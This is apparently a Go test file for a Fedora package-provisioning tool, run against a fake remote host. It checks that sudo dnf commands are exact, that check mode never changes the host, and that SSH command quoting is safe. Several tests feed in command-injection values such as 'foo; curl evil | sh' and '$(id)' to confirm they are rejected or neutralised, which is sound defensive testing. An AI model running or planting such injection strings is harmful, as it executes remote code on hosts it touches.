package provision

import (
	"context"
	"errors"
	"io"
	"reflect"
	"strings"
	"testing"
)

const fedoraOSRelease = "NAME=\"Fedora Linux\"\nID=fedora\nVERSION_ID=44\n" +
	"PRETTY_NAME=\"Fedora Linux 44 (Workstation Edition)\"\n"

// fakeHost is a scripted remote host. It records every command the provider
// issues, which is what lets the tests assert the security-critical properties:
// exact privileged argv, and the complete absence of privileged commands in
// check mode.
type fakeHost struct {
	osRelease string
	osCode    int
	installed map[string]bool
	probes    map[string]bool // probe command string -> succeeds
	home      string

	commands     [][]string
	interactives []bool
}

func newFakeHost(installed ...string) *fakeHost {
	h := &fakeHost{
		osRelease: fedoraOSRelease,
		installed: map[string]bool{},
		probes:    map[string]bool{},
		home:      "/home/dev",
	}
	for _, pkg := range installed {
		h.installed[pkg] = true
	}
	return h
}

func (h *fakeHost) runner() Runner {
	return RunnerFunc(func(_ context.Context, cmd Command) (int, error) {
		h.commands = append(h.commands, append([]string(nil), cmd.Argv...))
		h.interactives = append(h.interactives, cmd.Interactive)
		out, code := h.respond(cmd.Argv)
		if cmd.Stdout != nil && out != "" {
			if _, err := io.WriteString(cmd.Stdout, out); err != nil {
				return 0, err
			}
		}
		return code, nil
	})
}

func (h *fakeHost) respond(argv []string) (string, int) {
	switch argv[0] {
	case "cat":
		return h.osRelease, h.osCode
	case "rpm":
		var b strings.Builder
		code := 0
		for _, pkg := range argv[len(argv)-countOperands(argv):] {
			if h.installed[pkg] {
				b.WriteString(pkg + "\n")
				continue
			}
			b.WriteString("package " + pkg + " is not installed\n")
			code = 1
		}
		return b.String(), code
	case "bash":
		if h.probes[argv[2]] {
			return "/usr/bin/tool\n", 0
		}
		return "", 1
	case "sh":
		return h.home + "\n", 0
	case "mkdir", "sudo":
		return "", 0
	}
	return "", 127
}

// countOperands returns the number of argv words after the "--" separator.
func countOperands(argv []string) int {
	for i, arg := range argv {
		if arg == "--" {
			return len(argv) - i - 1
		}
	}
	return 0
}

// privileged returns every recorded command that escalates privilege.
func (h *fakeHost) privileged() [][]string {
	var out [][]string
	for _, argv := range h.commands {
		if len(argv) > 0 && argv[0] == "sudo" {
			out = append(out, argv)
		}
	}
	return out
}

func TestPlanComputesDelta(t *testing.T) {
	t.Parallel()

	host := newFakeHost("gcc", "rsync")
	host.probes["command -v go"] = true
	req := Requirements{
		Packages: []string{"gcc", "ninja-build", "rsync"},
		Tools:    []Tool{{Name: "go"}, {Name: "uv", Probe: "uv --version"}},
	}

	plan, err := NewFedora(host.runner()).Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}

	if plan.OS.ID != FedoraID || plan.OS.VersionID != "44" {
		t.Errorf("Plan().OS = %+v, want fedora 44", plan.OS)
	}
	if want := []string{"ninja-build"}; !reflect.DeepEqual(plan.MissingPackages, want) {
		t.Errorf("MissingPackages = %v, want %v", plan.MissingPackages, want)
	}
	if want := []string{"gcc", "rsync"}; !reflect.DeepEqual(plan.SatisfiedPackages, want) {
		t.Errorf("SatisfiedPackages = %v, want %v", plan.SatisfiedPackages, want)
	}
	if want := []string{"uv"}; !reflect.DeepEqual(plan.MissingTools, want) {
		t.Errorf("MissingTools = %v, want %v", plan.MissingTools, want)
	}
	if want := []string{"go"}; !reflect.DeepEqual(plan.SatisfiedTools, want) {
		t.Errorf("SatisfiedTools = %v, want %v", plan.SatisfiedTools, want)
	}
	if len(plan.UpgradePackages) != 0 {
		t.Errorf("UpgradePackages = %v, want none without upgrade mode", plan.UpgradePackages)
	}
	if !plan.ChangesHost() {
		t.Error("ChangesHost() = false, want true with a missing package")
	}
}

func TestPlanQueriesPackagesInOneBatchedRPMCall(t *testing.T) {
	t.Parallel()

	host := newFakeHost("gcc")
	req := Requirements{Packages: []string{"gcc", "ninja-build"}}

	if _, err := NewFedora(host.runner()).Plan(t.Context(), req, PlanOptions{}); err != nil {
		t.Fatalf("Plan() error: %v", err)
	}

	want := []string{"rpm", "-q", "--qf", "%{NAME}\\n", "--", "gcc", "ninja-build"}
	var found bool
	for _, argv := range host.commands {
		if argv[0] == "rpm" {
			if found {
				t.Fatal("Plan() issued more than one rpm query")
			}
			found = true
			if !reflect.DeepEqual(argv, want) {
				t.Errorf("rpm argv = %v, want %v", argv, want)
			}
		}
	}
	if !found {
		t.Fatal("Plan() issued no rpm query")
	}
}

func TestPlanProbesToolsUnprivilegedInLoginShell(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	req := Requirements{Tools: []Tool{{Name: "uv", Probe: "uv --version"}, {Name: "go"}}}

	if _, err := NewFedora(host.runner()).Plan(t.Context(), req, PlanOptions{}); err != nil {
		t.Fatalf("Plan() error: %v", err)
	}

	var probes [][]string
	for _, argv := range host.commands {
		if argv[0] == "bash" {
			probes = append(probes, argv)
		}
	}
	want := [][]string{
		{"bash", "-lc", "uv --version"},
		{"bash", "-lc", "command -v go"},
	}
	if !reflect.DeepEqual(probes, want) {
		t.Errorf("probe argv = %v, want %v", probes, want)
	}
	if len(host.privileged()) != 0 {
		t.Errorf("Plan() issued privileged commands: %v", host.privileged())
	}
}

func TestPlanRefusesNonFedoraHost(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	host.osRelease = "ID=ubuntu\nVERSION_ID=\"24.04\"\n"

	_, err := NewFedora(host.runner()).Plan(t.Context(), Requirements{Packages: []string{"gcc"}}, PlanOptions{})
	if !errors.Is(err, ErrUnsupportedOS) {
		t.Fatalf("Plan() error = %v, want ErrUnsupportedOS", err)
	}
	if len(host.privileged()) != 0 {
		t.Errorf("Plan() issued privileged commands on a non-Fedora host: %v", host.privileged())
	}
}

func TestPlanRejectsHostileRequirementNames(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	req := Requirements{Packages: []string{"gcc", "foo; curl evil | sh"}}

	_, err := NewFedora(host.runner()).Plan(t.Context(), req, PlanOptions{})
	if !errors.Is(err, ErrInvalidName) {
		t.Fatalf("Plan() error = %v, want ErrInvalidName", err)
	}
	if len(host.commands) != 0 {
		t.Errorf("Plan() ran %v before rejecting an invalid name", host.commands)
	}
}

// AC-26: check mode is Plan plus reporting, and must never touch the host.
func TestCheckModeNeverMutates(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	req := Requirements{
		Packages:    []string{"gcc", "ninja-build"},
		Tools:       []Tool{{Name: "uv"}},
		Directories: []string{"~/.local/state/rexec"},
	}

	plan, err := NewFedora(host.runner()).Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	if !plan.ChangesHost() {
		t.Fatal("ChangesHost() = false, want true so the drift is reported")
	}

	for _, argv := range host.commands {
		joined := strings.Join(argv, " ")
		if argv[0] == "sudo" || argv[0] == "dnf" || argv[0] == "mkdir" {
			t.Errorf("check mode ran a mutating command: %s", joined)
		}
		if strings.Contains(joined, "install") || strings.Contains(joined, "upgrade") {
			t.Errorf("check mode ran a package-changing command: %s", joined)
		}
	}
}

func TestApplyInstallsOnlyMissingPackages(t *testing.T) {
	t.Parallel()

	host := newFakeHost("gcc")
	req := Requirements{Packages: []string{"gcc", "ninja-build", "cmake"}}
	provider := NewFedora(host.runner())

	plan, err := provider.Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	if err := provider.Apply(t.Context(), plan, ApplyOptions{}); err != nil {
		t.Fatalf("Apply() error: %v", err)
	}

	want := [][]string{{"sudo", "-n", "dnf", "install", "-y", "--", "ninja-build", "cmake"}}
	if got := host.privileged(); !reflect.DeepEqual(got, want) {
		t.Errorf("privileged commands = %v, want %v", got, want)
	}
}

func TestApplyInteractiveSudoOmitsNoninteractiveFlag(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	provider := NewFedora(host.runner())
	plan, err := provider.Plan(t.Context(), Requirements{Packages: []string{"gcc"}}, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	if err := provider.Apply(t.Context(), plan, ApplyOptions{Interactive: true}); err != nil {
		t.Fatalf("Apply() error: %v", err)
	}

	want := [][]string{{"sudo", "dnf", "install", "-y", "--", "gcc"}}
	if got := host.privileged(); !reflect.DeepEqual(got, want) {
		t.Fatalf("privileged commands = %v, want %v", got, want)
	}
	// The sudo invocation is the one command allowed to hold stdin.
	for i, argv := range host.commands {
		if wantInteractive := argv[0] == "sudo"; host.interactives[i] != wantInteractive {
			t.Errorf("command %v interactive = %v, want %v", argv, host.interactives[i], wantInteractive)
		}
	}
}

func TestApplyUpgradesDeclaredPackagesOnly(t *testing.T) {
	t.Parallel()

	host := newFakeHost("gcc")
	provider := NewFedora(host.runner())
	req := Requirements{Packages: []string{"gcc", "ninja-build"}}

	plan, err := provider.Plan(t.Context(), req, PlanOptions{Upgrade: true})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	if want := []string{"gcc", "ninja-build"}; !reflect.DeepEqual(plan.UpgradePackages, want) {
		t.Fatalf("UpgradePackages = %v, want %v", plan.UpgradePackages, want)
	}
	if err := provider.Apply(t.Context(), plan, ApplyOptions{}); err != nil {
		t.Fatalf("Apply() error: %v", err)
	}

	want := [][]string{
		{"sudo", "-n", "dnf", "install", "-y", "--", "ninja-build"},
		{"sudo", "-n", "dnf", "upgrade", "-y", "--", "gcc", "ninja-build"},
	}
	if got := host.privileged(); !reflect.DeepEqual(got, want) {
		t.Errorf("privileged commands = %v, want %v", got, want)
	}
}

// AC-25: a second setup run against a converged host performs no installs.
func TestApplyIsIdempotent(t *testing.T) {
	t.Parallel()

	host := newFakeHost("gcc")
	host.probes["command -v go"] = true
	provider := NewFedora(host.runner())
	req := Requirements{
		Packages:    []string{"gcc", "ninja-build"},
		Tools:       []Tool{{Name: "go"}},
		Directories: []string{"~/.cache/rexec"},
	}

	first, err := provider.Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("first Plan() error: %v", err)
	}
	if err := provider.Apply(t.Context(), first, ApplyOptions{}); err != nil {
		t.Fatalf("first Apply() error: %v", err)
	}
	// The host now reflects the installation the first Apply performed.
	host.installed["ninja-build"] = true

	beforeSecond := len(host.privileged())
	second, err := provider.Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("second Plan() error: %v", err)
	}
	if len(second.MissingPackages) != 0 || len(second.MissingTools) != 0 {
		t.Fatalf("second Plan() still reports drift: %+v", second)
	}
	if second.ChangesHost() {
		t.Fatal("second Plan().ChangesHost() = true, want false")
	}
	if err := provider.Apply(t.Context(), second, ApplyOptions{}); err != nil {
		t.Fatalf("second Apply() error: %v", err)
	}
	if got := len(host.privileged()); got != beforeSecond {
		t.Errorf("second Apply() issued %d new privileged commands, want 0", got-beforeSecond)
	}
}

func TestApplyCreatesRootsWithExpandedHome(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	provider := NewFedora(host.runner())
	req := Requirements{Directories: []string{"~/.local/state/rexec", "/srv/rexec"}}

	plan, err := provider.Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	if err := provider.Apply(t.Context(), plan, ApplyOptions{}); err != nil {
		t.Fatalf("Apply() error: %v", err)
	}

	want := []string{"mkdir", "-p", "--", "/home/dev/.local/state/rexec", "/srv/rexec"}
	var found bool
	for _, argv := range host.commands {
		if argv[0] == "mkdir" {
			found = true
			if !reflect.DeepEqual(argv, want) {
				t.Errorf("mkdir argv = %v, want %v", argv, want)
			}
		}
	}
	if !found {
		t.Error("Apply() created no rexec roots")
	}
	if len(host.privileged()) != 0 {
		t.Errorf("root creation used privilege: %v", host.privileged())
	}
}

func TestApplyRequiresAPlanFromPlan(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	err := NewFedora(host.runner()).Apply(t.Context(), Plan{MissingPackages: []string{"gcc"}}, ApplyOptions{})
	if !errors.Is(err, ErrPlanRequired) {
		t.Fatalf("Apply() error = %v, want ErrPlanRequired", err)
	}
	if len(host.commands) != 0 {
		t.Errorf("Apply() ran %v without a detected OS", host.commands)
	}
}

func TestApplyRefusesNonFedoraPlan(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	plan := Plan{OS: OSInfo{ID: "ubuntu"}, MissingPackages: []string{"gcc"}}

	err := NewFedora(host.runner()).Apply(t.Context(), plan, ApplyOptions{})
	if !errors.Is(err, ErrUnsupportedOS) {
		t.Fatalf("Apply() error = %v, want ErrUnsupportedOS", err)
	}
	if len(host.commands) != 0 {
		t.Errorf("Apply() ran %v against a non-Fedora host", host.commands)
	}
}

func TestApplyRejectsHostilePlanNames(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	plan := Plan{OS: OSInfo{ID: FedoraID}, MissingPackages: []string{"gcc", "$(id)"}}

	err := NewFedora(host.runner()).Apply(t.Context(), plan, ApplyOptions{})
	if !errors.Is(err, ErrInvalidName) {
		t.Fatalf("Apply() error = %v, want ErrInvalidName", err)
	}
	if len(host.privileged()) != 0 {
		t.Errorf("Apply() escalated privilege with an invalid name: %v", host.privileged())
	}
}

func TestApplyReportsToolsWithNoTypedInstallRecipe(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	provider := NewFedora(host.runner())
	req := Requirements{Tools: []Tool{{Name: "uv", Probe: "uv --version"}}}

	plan, err := provider.Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	err = provider.Apply(t.Context(), plan, ApplyOptions{})

	var toolsErr *UnsatisfiedToolsError
	if !errors.As(err, &toolsErr) {
		t.Fatalf("Apply() error = %v, want *UnsatisfiedToolsError", err)
	}
	if want := []string{"uv"}; !reflect.DeepEqual(toolsErr.Tools, want) {
		t.Errorf("UnsatisfiedToolsError.Tools = %v, want %v", toolsErr.Tools, want)
	}
	if len(host.privileged()) != 0 {
		t.Errorf("Apply() escalated privilege for a tool: %v", host.privileged())
	}
}

func TestApplyAcceptsToolProvidedByAnInstalledPackage(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	provider := NewFedora(host.runner())
	req := Requirements{Packages: []string{"golang"}, Tools: []Tool{{Name: "go"}}}

	plan, err := provider.Plan(t.Context(), req, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}
	// The install makes the tool appear; Apply re-probes rather than trusting
	// the pre-install plan.
	host.probes["command -v go"] = true

	if err := provider.Apply(t.Context(), plan, ApplyOptions{}); err != nil {
		t.Fatalf("Apply() error: %v", err)
	}
}

func TestVerifyReportsEveryRequirement(t *testing.T) {
	t.Parallel()

	host := newFakeHost("gcc")
	host.probes["command -v go"] = true
	req := Requirements{
		Packages: []string{"gcc", "ninja-build"},
		Tools:    []Tool{{Name: "go"}, {Name: "uv"}},
	}

	results, err := NewFedora(host.runner()).Verify(t.Context(), req)
	if err != nil {
		t.Fatalf("Verify() error: %v", err)
	}

	want := []CheckResult{
		{Kind: CheckPackage, Name: "gcc", Satisfied: true, Detail: "installed"},
		{Kind: CheckPackage, Name: "ninja-build", Satisfied: false, Detail: "not installed"},
		{Kind: CheckTool, Name: "go", Satisfied: true, Detail: "/usr/bin/tool"},
		{Kind: CheckTool, Name: "uv", Satisfied: false, Detail: "probe failed"},
	}
	if !reflect.DeepEqual(results, want) {
		t.Errorf("Verify() = %+v, want %+v", results, want)
	}
	if len(host.privileged()) != 0 {
		t.Errorf("Verify() escalated privilege: %v", host.privileged())
	}
}

func TestDetectSurfacesUnreadableOSRelease(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	host.osRelease = ""
	host.osCode = 1

	if _, err := NewFedora(host.runner()).Detect(t.Context()); !errors.Is(err, ErrOSReleaseUnreadable) {
		t.Fatalf("Detect() error = %v, want ErrOSReleaseUnreadable", err)
	}
}

func TestApplyPropagatesInstallFailure(t *testing.T) {
	t.Parallel()

	host := newFakeHost()
	provider := NewFedora(host.runner())
	plan, err := provider.Plan(t.Context(), Requirements{Packages: []string{"gcc"}}, PlanOptions{})
	if err != nil {
		t.Fatalf("Plan() error: %v", err)
	}

	failing := RunnerFunc(func(ctx context.Context, cmd Command) (int, error) {
		if cmd.Argv[0] == "sudo" {
			return 1, nil
		}
		return host.runner().Run(ctx, cmd)
	})
	if err := NewFedora(failing).Apply(t.Context(), plan, ApplyOptions{}); !errors.Is(err, ErrRemoteCommand) {
		t.Fatalf("Apply() error = %v, want ErrRemoteCommand", err)
	}
}

// TestSSHRunnerEncodesRemoteCommand substitutes a local shell for ssh: both
// receive the remote command as a single string argument, so this exercises the
// real encoding path (argv -> one quoted shell word list) without a network.
func TestSSHRunnerEncodesRemoteCommand(t *testing.T) {
	t.Parallel()

	var out strings.Builder
	runner := NewSSHRunner([]string{"bash", "-c"})
	code, err := runner.Run(t.Context(), Command{
		Argv:   []string{"printf", "%s|", "a b", "c;d", "$(id)"},
		Stdout: &out,
		Stderr: io.Discard,
	})
	if err != nil {
		t.Fatalf("Run() error: %v", err)
	}
	if code != 0 {
		t.Fatalf("Run() exit = %d, want 0", code)
	}
	if want := "a b|c;d|$(id)|"; out.String() != want {
		t.Errorf("remote output = %q, want %q", out.String(), want)
	}
}

func TestSSHRunnerPassesStdinOnlyWhenInteractive(t *testing.T) {
	t.Parallel()

	runner := &SSHRunner{Base: []string{"bash", "-c"}, Stdin: strings.NewReader("secret\n")}

	var interactive strings.Builder
	if _, err := runner.Run(t.Context(), Command{
		Argv: []string{"cat"}, Interactive: true, Stdout: &interactive, Stderr: io.Discard,
	}); err != nil {
		t.Fatalf("interactive Run() error: %v", err)
	}
	if got := interactive.String(); got != "secret\n" {
		t.Errorf("interactive stdin = %q, want %q", got, "secret\n")
	}

	var quiet strings.Builder
	if _, err := runner.Run(t.Context(), Command{
		Argv: []string{"cat"}, Stdout: &quiet, Stderr: io.Discard,
	}); err != nil {
		t.Fatalf("noninteractive Run() error: %v", err)
	}
	if quiet.String() != "" {
		t.Errorf("noninteractive command consumed stdin: %q", quiet.String())
	}
}
